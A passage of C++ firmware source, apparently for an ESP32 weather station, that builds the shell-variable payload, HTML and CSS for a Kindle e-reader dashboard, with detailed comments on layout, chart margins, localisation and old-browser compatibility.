    // CH_Z0..CH_Z4, the second line's own values down the right, when it is a
    // different metric from the first (KdChartPick::own) — always sent, empty
    // otherwise, so a reader never keeps a scale from an earlier payload.
    const bool chartOwn = pick.own && haveB;
    bool haveAny = false;
    for (int side = 0; side < 2; side++) {
        float clo = 1e9f, chi = -1e9f, cspan;
        if (side == 0) chartRange(tOut, haveA, clo, chi);
        if (side == 1 || !chartOwn) chartRange(tIn, haveB, clo, chi);
        const bool have = (side == 0 || chartOwn) && clo <= chi;
        if (side == 0 || chartOwn) haveAny = haveAny || clo <= chi;
        chartScale(clo, chi, cspan);
        for (int k = 0; k <= 4; k++) {
            char lbl[12] = "";
            if (have) kdChartAxisLabel(lbl, sizeof(lbl), chi - cspan * (float)k / 4.0f, pick, side);
            char key[16];
            snprintf(key, sizeof(key), side ? "CH_Z%d" : "CH_Y%d", k);
            kdShellVar(s, key, lbl);
            s->printf(side ? "CH_Z%dW=%u\n" : "CH_Y%dW=%u\n", k, have ? kdAdvanceMille(lbl) : 0u);
        }
    }
    {
        // The hour axis: -23h, -17h, -11h, -5h and "now". Fixed strings, so
        // the reader could hold them — but then "now" would be English on a
        // Bulgarian panel, and the stride would be written down twice.
        for (int k = 0; k < 5; k++) {
            char lbl[12];
            if (k == 4) snprintf(lbl, sizeof(lbl), "%s", KD_T("now", "сега"));
            else        kdChartTick(lbl, sizeof(lbl), k * 6, chartFine);
            char key[16];
            snprintf(key, sizeof(key), "CH_H%d", k);
            kdShellVar(s, key, lbl);
            s->printf("CH_H%dW=%u\n", k, kdAdvanceMille(lbl));
        }

        // WHERE THE PLOT AREA IS INSIDE THE IMAGE, in image pixels, ASKED FOR
        // rather than re-derived. These were a copy of ChartBmpCtx::init()'s
        // arithmetic, which is the thing the comment claimed they avoided: a
        // margin change there would have left the axis labels annotating a
        // plot area the image no longer had, and nothing compiles the shell
        // script that draws them.
        const uint16_t cw = ChartBmp::imageW(skin.fbinkResW);
        const uint16_t ch = ChartBmp::imageH(skin.fbinkResW);
        s->printf("CH_L=%d\nCH_R=%d\nCH_T=%d\nCH_B=%d\n",
                  ChartBmp::marginL(cw), ChartBmp::marginR(cw, chartOwn),
                  ChartBmp::marginT(ch), ChartBmp::marginB(ch));
        // And the same for the image a reader that follows the layout asks for
        // — /kindle/graph.bmp?h=LY_GR_H — which is as tall as the layout left
        // the chart. CH_T/CH_B above stay the fixed image's, because a reader
        // running an older script still fetches that one.
        {
            const uint16_t fh = ChartBmp::clampH(
                (uint16_t)kdFlowPanel(rd.flow.grH, resW), skin.fbinkResW);
            s->printf("LY_CH_T=%d\nLY_CH_B=%d\n",
                      ChartBmp::marginT(fh), ChartBmp::marginB(fh));
            // ...and as wide: ?w=LY_GR_W on the landscape page, where the
            // chart is beside the readings; the fixed width upright.
            const uint16_t fw = rd.flow.land
                ? ChartBmp::clampW((uint16_t)(kdFlowPanel(rd.flow.grW, resW) & ~7),
                                   skin.fbinkResW)
                : cw;
            s->printf("LY_CH_L=%d\nLY_CH_R=%d\n",
                      ChartBmp::marginL(fw), ChartBmp::marginR(fw, chartOwn));
        }

        // What the page prints inside the empty chart. A bare grid reads as
        // "nothing is happening outside" rather than "this has not filled in
        // yet". No "24 hour" in it: the first hours' chart covers two.
        kdShellVar(s, "CH_NOTE", haveAny ? "" :
                   KD_T("The record fills as readings arrive.",
                        "Записът се попълва с постъпването на данни."));
    }

    // ── An update for the reader's own scripts ──────────────────────────────
    //
    // Sent only to a reader that said which version it runs (?pkg=), only
    // while a package is on offer, and only when that reader runs something
    // else — docs/KINDLE_UPDATE.md §3. The reader downloads /kindle/pkg.tar,
    // checks it against these three and installs it; a reader on an older
    // script sends no ?pkg= and is never offered anything it cannot use.
    {
        KindlePkgOffer po;
        if (kindlePkgOffer(req, po)) {
            kdShellVar(s, "PKG_VER", po.ver);
            kdShellVar(s, "PKG_MD5", po.md5);
            kdShellUint(s, "PKG_SIZE", (unsigned long)po.size);
        }
    }

    // ── The last line, and the reason there is one ──────────────────────────
    //
    // THE PANEL CANNOT OTHERWISE TELL A WHOLE PAYLOAD FROM THE FIRST PART OF
    // ONE. This is streamed off an ESP32 while it is also serving the web UI
    // and taking readings, to a ten-year-old reader on wifi; when that
    // connection dies mid-payload, busybox wget does not always call the short
    // read an error, and what lands on the Kindle parses perfectly — every key
    // past the cut simply absent. The page then comes up with a third of its
    // values blank and nothing anywhere to say why, which is exactly the
    // failure the BMP's own length field already catches for the chart.
    //
    // One key, always emitted, always last: update_dash.sh's payload_ok()
    // refuses a payload without it and keeps the previous one instead. A
    // reader running an older script ignores it like any key it does not know.
    s->print("END=1\n");

    // Cut short is worse than not sent: the reader keeps its last payload on
    // a 503, and would refuse one without END=1 anyway.
    if (pay->buf.failed()) { sendBusyResponse(req); return; }
    AsyncWebServerResponse* res = req->beginResponse("text/plain", pay->buf.size(),
        [owner](uint8_t* out, size_t maxLen, size_t) -> size_t { return owner->buf.read(out, maxLen); });
    if (!res) { sendBusyResponse(req); return; }
    req->send(res);
}

/// Appends `sheet` to `p`, replacing every "$n" / "$-n" with kdPx(n). The
/// sheet is the KD_S/KD_N literal in handleKindle(); see the note there. A '$'
/// not followed by a digit or a '-' is copied as it is.
static void kdEmitSheet(String& p, const char* sheet) {
    const char* seg = sheet;
    for (const char* d; (d = strchr(seg, '$')) != nullptr; ) {
        const char* q = d + 1;
        const bool neg = (*q == '-');
        if (neg) q++;
        if (*q < '0' || *q > '9') {             // not a placeholder
            p.concat(seg, (unsigned)(q - seg));
            seg = q;
            continue;
        }
        p.concat(seg, (unsigned)(d - seg));
        int n = 0;
        while (*q >= '0' && *q <= '9') n = n * 10 + (*q++ - '0');
        p += kdPx(neg ? -n : n);
        seg = q;
    }
    p += seg;
}

static void appendChartSection(String& p, const KdRender& rd,
                               const TrendRing::Hour* tOut, const TrendRing::Hour* tIn,
                               bool haveOut, bool haveIn, bool rule) {
    // Beside the readings on the landscape page, where the hairline
    // between the columns is the separator.
    if (rule) p += F("<div class=\"rule\"></div>");
    p += F("<div class=\"sec\">");
    char al[72];
    kdChartAlertText(al, sizeof(al), rd.chart);
    if (al[0]) {
        p += F("<span class=\"al\">");
        appendEscaped(p, al);
        p += F("</span>");
    }
    p += rd.chartFine ? kdT("Last 2 hours", "Последните 2 часа")
                      : kdT("Last 24 hours", "Последните 24 часа");
    p += F("</div>");
    appendChart(p, tOut, tIn, haveOut, haveIn, kdPx(kdFlowHtmlChartH(rd.flow)),
                kdPx(rd.flow.grW), rd.chartFine, rd.chart);
    // The key names the lines the chart DREW, which is what appendChart's
    // own lo > hi test turns on — not the series the ring is tracking.
    const bool drewOut = haveOut && seriesHasData(tOut);
    const bool drewIn  = haveIn  && seriesHasData(tIn);
    if (drewOut || drewIn) {
        // The two swatches must be drawn with the same stroke as the lines
        // they stand for — .l-out #000/3, .l-in #777/2 dashed — or the key
        // describes a chart the reader is not looking at.
        p += F("<table class=\"key\"><tr><td>");
        appendKeySwatch(p, "#000", 3, false);
        p += ' ';
        if (rd.chart.label[0]) appendEscaped(p, rd.chart.label[0]);
        else                   p += kdT("outside mean", "средно навън");
        // Only where there is room for it: the landscape chart is narrower.
        if (rd.flow.keyBand) {
            p += F("<span class=\"dim\">");
            p += kdT(", shaded band = hourly low to high",
                     ", сивото е час. мин&ndash;макс");
            p += F("</span>");
        }
        p += F("</td><td style=\"text-align:right\">");
        if (drewIn) {
            appendKeySwatch(p, "#777", 2, true);
            p += ' ';
            if (rd.chart.label[1]) appendEscaped(p, rd.chart.label[1]);
            else                   p += kdT("inside", "вътре");
            // On its own scale: say which side its values are on.
            if (rd.chart.own) p += kdT(" (right)", " (вдясно)");
        }
        p += F("</td></tr></table>");
    }
}

/// The landscape page, 800 x 600 — see kdFlowLand(): the clock and the week
/// strip in a row across the top, the readings beside the chart, the forecast
/// band with five outlook columns, and the footer.
static void appendLandBody(String& p, const KindleConfig& skin, uint32_t now,
                           const KdRender& rd,
                           const TrendRing::Hour* tOut, const TrendRing::Hour* tIn,
                           bool haveOut, bool haveIn) {
    const KdFlow& f = rd.flow;
    const bool week = (skin.showFlags & KSHOW_WEEK) && now > 1000000000u;
    if (f.clock || week) {
        p += F("<table class=\"trow\"><tr>");
        if (f.clock) {
            // The whole row when the week is not drawn beside it — which the
            // layout cannot know about a collector with no time yet.
            p += week ? F("<td class=\"tclk\">")
                      : F("<td class=\"tclk\" style=\"width:100%;text-align:center\">");
            appendClock(p, skin, now);
            p += F("</td>");
        }
        if (week) {
            p += F("<td class=\"twk\">");
            appendWeekStrip(p, skin, now, false);
            p += F("</td>");
        }
        p += F("</tr></table><div class=\"rule\"></div>");
    }

    bool visible[KZ_COUNT];
    kdZoneVisibility(rd.res, visible);
    p += f.chart ? F("<table class=\"top\"><tr><td class=\"col-l\">")
                 : F("<table class=\"top\"><tr><td class=\"col-l\" width=\"100%\">");
    appendOutdoor(p, skin, rd, visible);
    appendIndoor(p, rd, visible, true);
    if (f.chart) {
        p += F("</td><td class=\"col-r sep\">");
        appendChartSection(p, rd, tOut, tIn, haveOut, haveIn, false);
    }
    p += F("</td></tr></table>");

#ifdef MODULE_FORECAST_ENABLED
    if (f.forecast) appendForecastSection(p, ForecastModule::OUTLOOK_N, kdWeekFcOn(skin, now));
#endif
}

// ---------------------------------------------------------------------------
// The wall page — kdFlowWall()
// ---------------------------------------------------------------------------
/// Where a block on the wall page starts: the layout's design pixel, less the
/// body's padding, which the box everything is placed in sits inside.
static void kdWallAt(String& p, const char* cls, int x, int y, int w = 0, int h = 0) {
    p += F("<div class=\"wa");
    if (cls && *cls) { p += ' '; p += cls; }
    p += F("\" style=\"left:");
    p += kdPx(x - 18);
    p += F("px;top:");
    p += kdPx(y - 14);
    p += F("px");
    if (w > 0) { p += F(";width:"); p += kdPx(w); p += F("px"); }
    if (h > 0) { p += F(";height:"); p += kdPx(h); p += F("px"); }
    p += F("\">");
}

/// The outdoor mean of the last 24 hours behind the wall page's headline, light
/// grey and thick, edge to edge of its row: the panel's own graph.bmp?line=1,
/// which the browser stretches over the row as an image.
static void appendHeroLine(String& p, const KdFlow& f, bool inv) {
    const int H = f.subY - f.heroY;
    kdWallAt(p, "", f.colLX, f.heroY, f.headW, H);
    p += F("<img src=\"/kindle/graph.bmp?line=1&amp;w=");
    p += f.headW;
    p += F("&amp;h=");
    p += H;
    if (inv) p += F("&amp;inv=1");
    p += F("\" width=\"100%\" height=\"100%\" alt=\"\" onerror=\"kdImgRetry(this)\"></div>");
}

/// White on black (KSLOTF_INV): the black plate, and a box the blocks drawn
/// on it go in, closed by the caller. The box takes no place of its own, so
/// they are still placed against the page's.
static void kdWallPlate(String& p, int x, int y, int w, int h) {
    kdWallAt(p, "invp", x, y, w, h);
    p += F("</div><div class=\"wi\">");
}

/// A hairline of the wall page: across when `w`, down when `h`.
static void kdWallRule(String& p, int x, int y, int w, int h) {
    kdWallAt(p, w ? "wr" : "wv", x, y, w, w ? 0 : h);
    p += F("</div>");
}

#ifdef MODULE_FORECAST_ENABLED
/// The forecast beside the clock: the condition word where a heading would
/// be, as large as the column allows up to the layout's size — "Променлива
/// облачност" has to fit the width "Ясно" does — the icon under it with the
/// wind and the age beside it, one to a line, and the day's high and low
/// under the icon.
static void appendWallForecast(String& p, const KdFlow& f) {
    const ForecastModule::Data d = forecastModule.snapshot();
    if (!d.valid) return;
    const char* word = forecastSummary(d);
    const unsigned adv = kdAdvanceMille(word);
    int sz = f.fcTextSz;
    if (adv) sz = kdfMax(12, kdfMin(sz, (int)(f.fcTextW * 1000u / adv)));
    kdWallAt(p, "wfc wfs ctr", f.fcTextX, f.fcTextY, f.fcTextW);
    p += F("<span style=\"font-size:"); p += kdPx(sz); p += F("px\">");
    p += word;
    p += F("</span></div>");
    kdWallAt(p, "", f.fcIconX, f.fcIconY);
    appendWeatherIcon(p, d.code, kdPx(KDF_WALL_FC_ICON));
    p += F("</div>");
    if (isfinite(d.highC) && isfinite(d.lowC)) {
        kdWallAt(p, "wfc fc-t", f.fcTempX, f.fcTempY);
        p += (int)lroundf(d.highC);
        p += F("&deg;/");
        p += (int)lroundf(d.lowC);
        p += F("&deg;</div>");
    }
    kdWallAt(p, "wfc wfw", f.fcWindX, f.fcWindY);
    if (isfinite(d.windKph)) {
        p += kdT("wind", "вятър");
        p += F("<br>");
        p += (int)(d.windKph + 0.5f);
        p += kdT(" km/h", " км/ч");
        p += F("<br>");
    }
    char age[16];
    forecastAgeText(age, sizeof(age), d.fetchedAt, (uint32_t)time(nullptr));
    p += age;
    p += F("</div>");
}
#endif

/// The wall page, 600 x 800: every block where kdFlowWall() put it, in one
/// box the height of the page down to the footer.
static void appendWallBody(String& p, const KindleConfig& skin, uint32_t now,
                           const KdRender& rd) {
    const KdFlow& f = rd.flow;
    const KdResolved* res = rd.res;
    const KindleZones& zones = kdSlots();
    bool visible[KZ_COUNT];
    kdZoneVisibility(res, visible);

    p += F("<div class=\"wl\" style=\"height:");
    p += kdPx(f.footY - 14);
    p += F("px\">");

    // ── The headline, across the page ──
    // White on black when it asked to be: a plate under its whole row.
    const bool hInv = kdPlated(res, KZ_HERO);
    if (hInv)
        kdWallPlate(p, f.colLX - 6, f.groupY - 6, f.headW + 12, f.headRuleY - 4 - (f.groupY - 6));
    // The outdoor line behind the figures, on the plate.
    if (rd.heroLine) appendHeroLine(p, f, hInv);
    kdWallAt(p, rd.ban.text[0] ? "lab ban" : "lab", f.colLX, f.groupY, f.headW);
    appendOutHead(p, rd);
    if ((skin.showFlags & KSHOW_BATTERY) && batteryWarningActive())
        appendBatteryBadge(p);
    p += F("</div>");
    const bool big = (skin.showFlags & KSHOW_BIG) && zones.z[KZ_BIG].used() &&
                     res[KZ_BIG].ok;
    kdWallAt(p, big ? "head" : "head ctr", f.colLX, f.heroY, f.headW);
    appendValue(p, res[KZ_HERO], zones.z[KZ_HERO], "v1");
    if (big) {
        p += F("<span class=\"slash\">/</span>");
        appendValue(p, res[KZ_BIG], zones.z[KZ_BIG], "v2");
    }
    p += F("</div>");
    if (rd.sub[0]) {
        kdWallAt(p, big ? "sub" : "sub ctr", f.colLX, f.subY, f.headW);
        appendEscaped(p, rd.sub);
        p += F("</div>");
    }
    if (hInv) p += F("</div>");
    kdWallRule(p, 18, f.headRuleY, 564, 0);

    // ── The grid, on the left ──
    if (f.gridNRows) {
        uint8_t used[KZ_GRID_COUNT];
        const int n = kdGridUsed(zones, visible, used);
        int at = 0;
        // A hairline between the places, across between the rows and down
        // between the two of a row: at the middle of the air between the
        // rows, and 8 px left of a cell, in the gutter its neighbour keeps.
        const int cellH = f.labSz + 4 + f.gridValSz;
        for (int r = 0; r < f.gridNRows; r++) {
            const int y = f.gridY + r * f.gridRowH;
            if (r) kdWallRule(p, f.colLX, y - (f.gridRowH - cellH) / 2, f.colLW - 8, 0);
            for (int c = 1; c < f.gridRows[r]; c++)
                kdWallRule(p, f.colLX + c * f.colLW / f.gridRows[r] - 8, y - 2, 0, cellH + 4);
            kdWallAt(p, "", f.colLX, y, f.colLW);
            at = appendGridRow(p, rd, used, n, at, r);
            p += F("</div>");
        }
    }
    if (f.sepH > 0) kdWallRule(p, f.sepX, f.sepY, 0, f.sepH);

    // ── The indoor readings, one under the other ──
    if (f.inValSz1) {
        uint8_t used[KZ_INDOOR_COUNT];
        const int n = kdIndoorUsed(zones, visible, used);
        kdWallAt(p, "lab", f.inX, f.inLabY, f.inW);
        char head[72];
        kdGroupInText(head, sizeof(head), res, used, n);
        appendEscaped(p, head);
        p += F("</div>");
        for (int i = 0; i < n && i < 3; i++) {
            const int y = i == 0 ? f.inValY : (i == 1 ? f.inVal2Y : f.inVal3Y);
            const KdResolved& r = res[used[i]];
            const KindleSlot& sl = zones.z[used[i]];
            const bool inv = kdPlated(res, used[i]);
            const int vsz = i == 0 ? f.inValSz1 : f.inValSz;
            if (inv) {
                const int top = i ? y - f.labSz - 10 : y - 6;
                kdWallPlate(p, f.inX - 6, top, f.inW, y + vsz + 6 - top);
            }
            if (i) {
                kdWallAt(p, "", f.inX, y - f.labSz - 4, f.inW);
                kdLabOpen(p, kdCaption(rd, used[i]), f);
                p += F("</div></div>");
            }
            kdWallAt(p, "cv ctr", f.inX, y, f.inW);
            const char* cls = i == 0 ? "iv iv-1" : "iv";
            appendValue(p, r, sl, cls);
            p += F("</div>");
            if (inv) p += F("</div>");
        }
    }

    // ── The band at the foot: the clock, and the forecast beside it ──
    if (f.rule3Y < f.footY) {
        kdWallRule(p, 18, f.rule3Y, 564, 0);
        if (f.clock) {
            // Alone it is centred in the band, beside the forecast it starts
            // at the margin — see kdFlowWall().
            const bool alone = f.sep2H == 0;
            kdWallAt(p, alone ? "wclk ctr" : "wclk", 18, f.clY, alone ? 564 : f.clW);
            appendClock(p, skin, now);
            p += F("</div>");
        }
        if (f.sep2H > 0) kdWallRule(p, f.sep2X, f.sep2Y, 0, f.sep2H);
#ifdef MODULE_FORECAST_ENABLED
        if (f.forecast) appendWallForecast(p, f);
#endif
    }
    p += F("</div>");
}

/// The wall page's own rules, after the layout's: every block placed where
/// kdFlowWall() put it, the captions and the line under the headline in black
/// rather than grey, every value bold, and the hairlines at the rules' setting
/// — which kdWallSkin() has made the heaviest black unless it was chosen.
static void kdWallCss(String& p, const KindleConfig& skin, const KdFlow& f) {
    static const char* const style[3] = {"solid", "dashed", "dotted"};
    const int w = kdPx(kdRulePx(skin));
    const char* st  = style[kdRuleStyle(skin) % 3];
    const char* ink = kdRuleCss(kdRuleInk(skin), false);
    // The second value black like the first — and the inks a place was given
    // after it, so they still win. The rules' .wa is absolute, sized inline.
    p += F(".wa{position:absolute;white-space:nowrap;overflow:hidden}"
           ".wl .lab,.wl .head,.wl .sub,.wl .cv,.wfc{line-height:1;margin:0}"
           ".wl .lab,.wl .sub,.wl .slash{color:#000}.lu{text-transform:none}"
           ".wl .grid{margin-top:0}.wl .grid td{height:auto;vertical-align:top;text-align:center;padding:0}"
           ".wl .v1,.wl .v2,.wl .gv,.wl .iv{font-weight:700}"
           ".v2{color:#000}.ink-d{color:#444}.ink-m{color:#777}.ink-l{color:#aaa}"
           ".wa.wr{height:0;overflow:visible}.wa.wv{width:0;overflow:visible}"
           ".foot{margin-top:0}.wl .fc-t{font-weight:700;margin:0}.wl .wfw{color:#444;line-height:1.33}.wfs{font-weight:700}"
           ".wl .cv,.wl .gv{position:relative}.cl{position:absolute;left:0;top:0;width:100%;height:100%}"
           ".wl{position:relative;width:");
    p += kdPx(564);
    p += F("px}.wl .grid .lab{margin-bottom:"); p += kdPx(4);
    p += F("px}.wr{border-top:"); p += w; p += F("px ");
    p += st; p += ' '; p += ink;
    p += F("}.wv{border-left:"); p += w; p += F("px ");
    p += st; p += ' '; p += ink;
    p += F("}.wl .fc-t{font-size:"); p += kdPx(f.fcTempSz);
    p += F("px}.wfw{font-size:"); p += kdPx(f.fcWindSz); p += F("px}");
}

/// The page turned a quarter or a half: drawn upright in a box the size of
/// the turned page, and the box rotated onto the screen about its top-left
/// corner and moved back into view. -webkit- first, for the reader's old
/// WebKit, which has had 2D transforms since before any Kindle shipped it.
/// The body loses its padding to the box, which carries the same.
static void kdRotCss(String& p, uint8_t rot) {
    if (rot == KROT_0) return;
    const bool land = kdRotLandscape(rot);
    const int W = kdPx(land ? 800 : 600), H = kdPx(land ? 600 : 800);
    char t[64];
    switch (rot) {
        case KROT_90:  snprintf(t, sizeof(t), "translate(%dpx,0) rotate(90deg)", kdPx(600)); break;
        case KROT_180: snprintf(t, sizeof(t), "translate(%dpx,%dpx) rotate(180deg)",
                                kdPx(600), kdPx(800)); break;
        default:       snprintf(t, sizeof(t), "translate(0,%dpx) rotate(-90deg)", kdPx(800)); break;
    }
    p += F("body{padding:0;overflow:hidden}.rot{position:absolute;left:0;top:0;width:");
    p += W; p += F("px;height:"); p += H; p += F("px;padding:");
    p += kdPx(14); p += F("px "); p += kdPx(18);
    p += F("px;overflow:hidden;-webkit-transform-origin:0 0;transform-origin:0 0;"
           "-webkit-transform:");
    p += t; p += F(";transform:"); p += t; p += '}';
}

static void handleKindle(AsyncWebServerRequest* req) {
    // A unit of the heap budget first, before anything is built, held until
    // the page's last byte is out (KdPageResponse). No unit: a page that asks
    // again, and the reader keeps what it shows meanwhile.
    WebUnit unit;
    if (!unit.ok()) { kdSendBusyPage(req); return; }

    // THE LANGUAGE, FIRST, BEFORE ANYTHING IS WORDED. kdT() and the weekday and
    // month tables read one ambient value rather than taking a parameter each —
    // see DashboardStrings.h for why — and this is where it is set. Every page
    // is rendered start to finish on the async web server's own task, so
    // nothing else is looking at it in between.
    kdLangBegin(config.kindle.lang);
    kindleSlotsReady();

    // ONLY WHAT THIS PAGE STILL READS. The outdoor humidity and pressure and
    // the indoor humidity were fetched here when the layout hardwired them;
    // the places resolve their own readings now, and these were left behind
    // costing two ring-buffer lookups under the data mutex on every render.
    // The pressure series cost more: a full twenty-four-hour walk of the trend
    // ring, computed and then dropped.
    //
    // The two temperature series stay because the chart draws them. The
    // refresh cadence follows the newest of the places themselves (below),
    // whatever sensors they were given.

    const uint32_t now = (uint32_t)time(nullptr);

    // A clamped COPY, not a reference into the live config. The page reads
    // this a dozen times while it builds; taking the values once means a save
    // landing mid-render cannot produce a page whose stylesheet and markup
    // disagree about which clock is being drawn.
    KindleConfig skin = config.kindle;
    kdSkinClamp(skin);

    // The chart's two lines, the ones the reader chose — see kdChartPick().
    TrendRing::Hour tOut[TrendRing::HOURS];
    TrendRing::Hour tIn [TrendRing::HOURS];
    KdChartPick pick;
    kdChartPick(skin, pick);
    bool haveOut, haveIn;
    kdChartSeries(pick, now, tOut, tIn, haveOut, haveIn);
    const bool chartFine = kdChartWantsFine(tOut, tIn, haveOut, haveIn);
    if (chartFine) kdChartUseFine(now, pick, tOut, tIn, haveOut, haveIn);
    kdChartAlerts(pick, now);

    // The reader's own width, before the first size is taken — kdPx() reads
    // it from here until this function returns. See kdPageFor().
    const KdPage pg = kdPageFor(req, skin);
    KdPageScope pageScope(pg.w);

    // The places and where everything goes, once for the whole page: the
    // stylesheet's sizes and the markup's rows have to come from one answer.
    const uint8_t rot = kdRotFor(req, kdPageRot(skin));
    const bool wall = kdWallFor(skin.webStyle, rot, true);
    const bool heroLine = wall && (skin.showFlags & KSHOW_CHART);
    if (wall) kdWallSkin(skin);
    KdRender rd;
    kdRenderBegin(rd, skin, now, kdStandalone(), true, kdRotLandscape(rot), true, wall);
    rd.heroLine = heroLine;
    rd.chartFine = chartFine;
    rd.chart = pick;

    String p;
    if (!p.reserve(8200)) { kdSendBusyPage(req); return; }
    char buf[16];

    p += F("<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
           "<meta name=\"viewport\" content=\"width=");
    p += pg.screenW ? pg.screenW : pg.w;
    p += F("\">");
    // Newest of the two sensors: the page is current if either one is, and
    // waiting on the slower of the pair would show a stale outdoor reading.
    // The clock only makes its once-a-minute demand when it is actually drawn
    // — an unsynced device prints "clock not set" and has nothing to keep
    // fresh, so it must be allowed to back off like any other stale source.
    // The stored cadence, with the compile-time knobs as the defaults. 0 and
    // 0xFF are the "not configured" sentinels — see KindleConfig — so a device
    // that has never opened the settings form behaves exactly as it did before
    // the fields existed.
    KdCadence cad;
    if (skin.refreshSec)             cad.refreshSec      = skin.refreshSec;
    if (skin.followData != 0xFF)     cad.followData      = (skin.followData != 0);
    if (skin.clockPinRefresh != 0xFF) cad.clockPinRefresh = (skin.clockPinRefresh != 0);
    cad.clamp();

    uint32_t newest = 0;
    for (int i = 0; i < KZ_COUNT; i++)
        if (rd.res[i].ok && rd.res[i].ts > newest) newest = rd.res[i].ts;
    {
        char hm[12] = "";
        struct tm tmv;
        const time_t t = (time_t)now;
        if (now > KINDLE_MIN_REAL_TS && localtime_r(&t, &tmv))
            kdFmtTime(hm, sizeof(hm), tmv, skin.timeFormat);
        kdReloadAfter(p, kdRefreshDelaySec(newest, now, now > KINDLE_MIN_REAL_TS, cad), hm);
    }
    p += F("<title>");
    p += kdT("Weather", "Времето");
    p += F("</title>");
    kdAutoScript(p, req, skin);
    // A line image the collector answered busy (503, the heap budget) is asked
    // for again a few seconds later, three times, and then left out: a broken
    // image icon on the page is worse than a value without its line.
    p += F("<script>function kdImgRetry(i){var n=+(i.getAttribute('data-r')||0);"
           "if(n>2){i.style.visibility='hidden';return}i.setAttribute('data-r',n+1);"
           "setTimeout(function(){i.src=i.src.replace(/&r=\\d+$/,'')+'&r='+(n+1)},"
           "2000+n*1500)}</script>");
    p += F("<style>");

    // The stylesheet: every number in it is a 600-px-layout figure passed
    // through kdPx(). KD_S is a literal fragment, KD_N a scaled number —
    // reading a line as "fragment, number, fragment" is how to check one
    // against the design it came from.
    //
    // ONE CALL, NOT 271. The macros only build a string literal: KD_N(14)
    // becomes "$14", and the whole sheet below is one argument that
    // kdEmitSheet() walks at run time, scaling each $n as it goes. Written as
    // one `p +=` per fragment it was the same text plus 2.7 KB of call sites.
    // Keep it to KD_S and KD_N — no statement, no branch, no semicolon — both
    // because it is one expression and because tools/kindle_preview and
    // tools/check_kindle_parity.py rebuild this sheet by reading these lines.
    #define KD_S(lit) lit
    #define KD_N(n)   "$" #n
    kdEmitSheet(p,
    KD_S("body{font-family:Bookerly,Caecilia,Georgia,'Times New Roman',serif;"
         "margin:0;padding:")                 KD_N(14)
    KD_S("px ")                               KD_N(18)
    KD_S("px;background:#fff;color:#000;-webkit-text-size-adjust:none}"
         "*{box-sizing:border-box}"
         "table{width:100%;border-collapse:collapse}"
         "td{vertical-align:top;padding:0}")

    // Palette: #000 #444 #777 #aaa #d8d8d8 #fff. The panel has 16 real grey
    // levels — the dithering that argued against greys here comes from
    // gradients and from tones too close together, not from flat
    // well-separated fills. Spaced this far apart each renders solid.
    // ── The top block: two columns ──────────────────────────────────────────
    // Palette: #000 #444 #777 #aaa #d8d8d8 #fff. The panel has 16 real grey
    // levels — the dithering that argued against greys here comes from
    // gradients and from tones too close together, not from flat
    // well-separated fills. Spaced this far apart each renders solid.
    KD_S(".top td{padding:")                  KD_N(2)
    KD_S("px 0 ")                             KD_N(4)
    KD_S("px}")

    // Two classes, not one: .top td above is (0,1,1) and would otherwise
    // outrank a bare .sep (0,1,0), zeroing this padding and letting the rule
    // sit against the first glyph of the indoor block.
    KD_S(".top .sep{border-left:")             KD_N(1)
    KD_S("px solid #aaa;padding-left:")        KD_N(30)
    KD_S("px}")

    // The badge sits on the heading's own line, pushed right. float and not
    // flex: this page is built for a browser that may be WebKit 531, where
    // flexbox does not exist. A float has worked since 1996.
    // AND A NEGATIVE BOTTOM MARGIN, so a low battery never reflows the page.
    // The badge is a fixed 22 px tall in a caption line that is 20; floats
    // count towards the height of a table cell, so the two pixels it stood
    // proud by moved everything under it down on exactly the readers whose
    // battery is going. Pulling its margin box back inside the line makes the
    // page the same height whether the badge is drawn or not, which is what
    // tools/kindle_preview/README.md asks anyone changing this to check.
    KD_S(".bw{float:right;margin-top:") KD_N(-2)
    KD_S("px;margin-bottom:")           KD_N(-4)
    KD_S("px}")

    // ONE CAPTION STYLE FOR THE WHOLE PAGE. The group headings, the cell
    // captions and the section rules below all use it, so a reader who has
    // learnt what small tracked grey means on this page has learnt it once.
    KD_S(".lab{font-size:")                   KD_N(14)
    KD_S("px;letter-spacing:")                KD_N(2)
    KD_S("px;text-transform:uppercase;margin-bottom:") KD_N(2)
    KD_S("px;color:#777;white-space:nowrap;overflow:hidden}")

    // ── The headline ────────────────────────────────────────────────────────
    // HERO and BIG on one baseline with a slash between them. They are usually
    // one measurement of one parcel of air — 8.4° / 71% — and a line break
    // between those two puts a paragraph boundary through a single reading.
    //
    // nowrap and hidden rather than a smaller face at some width: the pair is
    // the one thing on the page that must not reflow, and the sizes below were
    // measured against the widest it gets, -12.4° / 100%.
    KD_S(".head{line-height:1.02;white-space:nowrap;overflow:hidden;letter-spacing:-")
    KD_N(1)
    KD_S("px}")
    KD_S(".v1{font-size:")                    KD_N(88)
    KD_S("px}")
    KD_S(".v2{font-size:")                    KD_N(52)
    KD_S("px;color:#444;letter-spacing:")     KD_N(-1)
    KD_S("px}")
    KD_S(".slash{font-size:")                 KD_N(52)
    KD_S("px;color:#aaa;letter-spacing:0;padding:0 ") KD_N(7)
    KD_S("px;position:relative;top:")         KD_N(-5)
    KD_S("px}")

    // The 24 h low-to-high and the age, on one line under the headline.
    // The 24 h low-to-high and the age, on one line under the headline. Set in
    // the page's mid grey rather than its dark one: it is context for the big
    // number above it, not a reading in its own right, and at #444 it competed
    // with the grid underneath. Switchable off entirely — see KSHOW_RANGE.
    KD_S(".sub{font-size:")                   KD_N(17)
    KD_S("px;margin-top:")                    KD_N(4)
    KD_S("px;line-height:1.45;color:#777;white-space:nowrap;overflow:hidden}")
    KD_S(".dim{color:#777}")

    // ── The two-by-two grid, and the indoor row ─────────────────────────────
    // The same shape at two sizes: caption above, value under it. A caption on
    // the value's own line would be denser, and it also makes every cell a
    // different width — six captions of different lengths put six numbers at
    // six different x. Above the value they all start at the cell's left edge.
    //
    // table-layout:fixed so the width attribute is obeyed. Without it the
    // browser sizes columns by content and a four-digit pressure beside a
    // two-digit humidity takes space the layout had allocated.
    KD_S(".grid,.inrow{table-layout:fixed;margin-top:") KD_N(8)
    KD_S("px}")
    KD_S(".grid td,.inrow td{padding:0 ")     KD_N(10)
    KD_S("px 0 0;vertical-align:top}")
    // A headline with nothing beside it, and a grid row of one, are centred
    // in their column — see appendOutdoor().
    KD_S(".ctr{text-align:center}.grid td.c1{text-align:center;padding:0}")
    KD_S(".cv{line-height:1.0;white-space:nowrap;overflow:hidden;letter-spacing:-")
    KD_N(1)
    KD_S("px}")
    // THE INDOOR ROW ALIGNS ALONG ITS BOTTOM, not its top. The first field has
